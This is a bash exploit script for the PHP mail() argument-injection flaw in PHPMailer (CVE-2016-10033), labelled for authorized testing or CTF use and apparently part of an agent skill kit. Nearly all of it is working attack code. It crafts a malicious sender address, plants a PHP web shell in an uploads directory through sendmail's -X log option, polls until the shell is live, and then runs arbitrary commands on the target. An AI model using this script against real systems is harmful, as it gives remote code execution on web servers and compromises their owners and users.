#!/usr/bin/env bash
# PHP mail() argument-injection -> RCE (PwnScriptum: PHPMailer CVE-2016-10033 et al.)
# Authorized testing / CTF only.
#
# Usage:
#   php_mail_rce.sh https://TARGET ['shell command']   # exploit, then run a command
#   php_mail_rce.sh --selfcheck                         # verify payload constraints
#
# Tune these to the target form (discover field names in step 1 of the SKILL):
EP="/contact.php"                 # endpoint that sends the mail
F_EMAIL="contact_email"           # the field that becomes the sender (setFrom)
F_BODY="contact_text"             # a field that lands in the message body
EXTRA="input_form=request"        # any other required field(s), & separated; "" if none
UPLOAD_DIR="/var/www/html/uploads"  # web-served writable dir (GET /uploads/ -> 403 == good)
UPLOAD_URL="uploads"              # how that dir is reached over HTTP
set -euo pipefail

# Build the injection address. Local part must be <=64 chars and the quoted
# string must close with a REAL (unescaped) quote right before '@'.  (traps 1 & 2)
build_email() { # $1 = shell filename
  printf '"a\\" -oQ/tmp/ -X%s/%s b"@x.com' "$UPLOAD_DIR" "$1"
}

selfcheck() {
  local ok=1
  local e lp
  e="$(build_email sh.php)"
  lp="${e%@*}"
  # trap 2: local part <= 64
  if [ "${#lp}" -le 64 ]; then echo "PASS local-part length ${#lp} <= 64"; else echo "FAIL local-part ${#lp} > 64"; ok=0; fi
  # trap 1: quoted string terminated by an unescaped quote before @
  if [[ "$lp" == *'"' && "$lp" != *'\"' ]]; then echo "PASS quoted local-part terminated by unescaped quote"; else echo "FAIL quote not properly terminated"; ok=0; fi
  # must carry the -X log option that becomes the webshell
  if [[ "$e" == *'-X'* ]]; then echo "PASS -X log option present"; else echo "FAIL no -X option"; ok=0; fi
  [ "$ok" = 1 ] && { echo "selfcheck OK"; return 0; } || { echo "selfcheck FAILED"; return 1; }
}

[ "${1:-}" = "--selfcheck" ] && { selfcheck; exit $?; }

B="${1:?target base url (or --selfcheck)}"; CMD="${2:-}"
sh="$(tr -dc a-z0-9 </dev/urandom | head -c4).php"
email="$(build_email "$sh")"
lp="${email%@*}"; [ "${#lp}" -le 64 ] || { echo "local part too long (${#lp}) - shorten UPLOAD_DIR/filename"; exit 1; }

cj=$(mktemp); curl -s -c "$cj" "$B/" >/dev/null || true
printf '%s' "$email" > "$cj.email"
curl -s -b "$cj" -X POST "$B$EP" \
  --data-urlencode "$F_EMAIL@$cj.email" \
  --data-urlencode "$F_BODY=<?php system(\$_GET[0]);?>" \
  ${EXTRA:+--data "$EXTRA"} -o /dev/null
echo "[+] submitted; dropping $UPLOAD_URL/$sh ; waiting for mail processing..." >&2

for _ in $(seq 1 12); do
  sleep 6
  if [ "$(curl -s -o /dev/null -w '%{http_code}' "$B/$UPLOAD_URL/$sh")" = 200 ]; then
    echo "[+] shell live at $B/$UPLOAD_URL/$sh" >&2
    [ -n "$CMD" ] && curl -s "$B/$UPLOAD_URL/$sh" --data-urlencode "0=$CMD" -G \
      | tr -c '[:print:]\n' '.' | grep -aiE 'uid=|flag|CTF|[|]' || true
    exit 0
  fi
done
echo "[-] shell did not appear (payload malformed, wrong UPLOAD_DIR, SMTP transport, or box reset)" >&2
exit 1
